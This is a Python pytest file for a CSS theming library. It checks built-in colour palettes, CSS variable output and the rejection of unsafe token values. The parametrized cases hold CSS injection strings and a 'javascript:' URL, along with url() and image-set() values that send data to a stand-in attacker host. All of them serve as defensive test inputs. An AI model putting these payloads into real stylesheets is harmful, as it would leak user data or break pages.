import pytest

from cssthema.domain.palettes.builtin import (
    BUILTIN_PALETTES,
    MAX_TOKEN_VALUE,
    TOKEN_NAMES,
    ordered_tokens,
    palette_to_css_vars,
    unsafe_token,
    validate_tokens,
)


def test_builtin_palettes_are_complete_and_unique() -> None:
    slugs = [p.slug for p in BUILTIN_PALETTES]
    assert slugs == [
        "terminal",
        "nord",
        "dracula",
        "catppuccin-mocha",
        "gruvbox-dark",
        "solarized-dark",
        "tokyo-night",
    ]
    assert len({p.id for p in BUILTIN_PALETTES}) == len(BUILTIN_PALETTES)
    for palette in BUILTIN_PALETTES:
        assert tuple(palette.tokens) == TOKEN_NAMES
        validate_tokens(palette.tokens)


def test_terminal_palette_matches_the_ui() -> None:
    terminal = BUILTIN_PALETTES[0]
    assert terminal.tokens["bg"] == "#141414"
    assert terminal.tokens["fg"] == "#dddddd"
    assert terminal.tokens["radius"] == "10px"
    assert terminal.tokens["font-mono"].startswith("ui-monospace")


def test_palette_to_css_vars() -> None:
    assert palette_to_css_vars({}) == ""
    assert palette_to_css_vars({"bg": " #000 ", "accent-fg": "#fff"}) == (
        ":root{--ct-bg:#000;--ct-accent-fg:#fff;}"
    )


@pytest.mark.parametrize(
    "tokens",
    [
        {"bg": "#000;}body{display:none"},
        {"bg": "red</style>"},
        {"bg": "/* x */"},
        {"bg": ""},
        {"Bg": "#000"},
        {"bg": "#000\n"},
        {"bg": "\\3c"},
    ],
)
def test_unsafe_tokens_are_rejected(tokens: dict[str, str]) -> None:
    with pytest.raises(ValueError):
        palette_to_css_vars(tokens)


def test_ordered_tokens() -> None:
    tokens = {"radius": "4px", "zeta": "1", "bg": "#000", "alpha": "2", "fg": "#fff"}
    assert list(ordered_tokens(tokens)) == ["bg", "fg", "radius", "alpha", "zeta"]


@pytest.mark.parametrize(
    "value",
    [
        "url(https://attacker.example/leak?k=a)",
        "url(//attacker.example/x)",
        "var(--ct-x, url(https://attacker.example/x))",
        'image-set("https://attacker.example/x" 1x)',
        'url("javascript:alert(1)")',
    ],
)
def test_tokens_may_not_load_external_urls(value: str) -> None:
    problem = unsafe_token({"bg": "#000", "leak": value})
    assert problem is not None and "leak" in problem


def test_safe_token_values_pass() -> None:
    tokens = {
        "bg": "#0b1020",
        "bg-image": "linear-gradient(180deg, #000 0%, rgba(0, 0, 0, 0.5) 100%)",
        "wallpaper": "url(data:image/png;base64,iVBORw0KGgo=)",
        "font": '"Inter", system-ui, sans-serif',
        "shadow": "0 1px 2px rgb(0 0 0 / 30%)",
    }
    assert unsafe_token(tokens) is None
    # Een host uit de allowlist van de installatie mag, zoals in de CSS van een thema.
    assert unsafe_token({"img": "url(https://cdn.example/a.png)"}, ["cdn.example"]) is None


def test_token_values_have_a_length_limit() -> None:
    validate_tokens({"bg": "#" + "0" * (MAX_TOKEN_VALUE - 1)})
    with pytest.raises(ValueError, match="te lang"):
        validate_tokens({"bg": "#" + "0" * MAX_TOKEN_VALUE})


@pytest.mark.parametrize(
    "value",
    ['"data:image/svg+xml,%3Csvg%3E"', "data:image/png,AA", 'image-set("data:image/png,AA" 1x)'],
)
def test_data_urls_only_inside_url(value: str) -> None:
    problem = unsafe_token({"img": value})
    assert problem is not None and "url(" in problem
    assert unsafe_token({"img": 'url("data:image/svg+xml,%3Csvg%3E")'}) is None
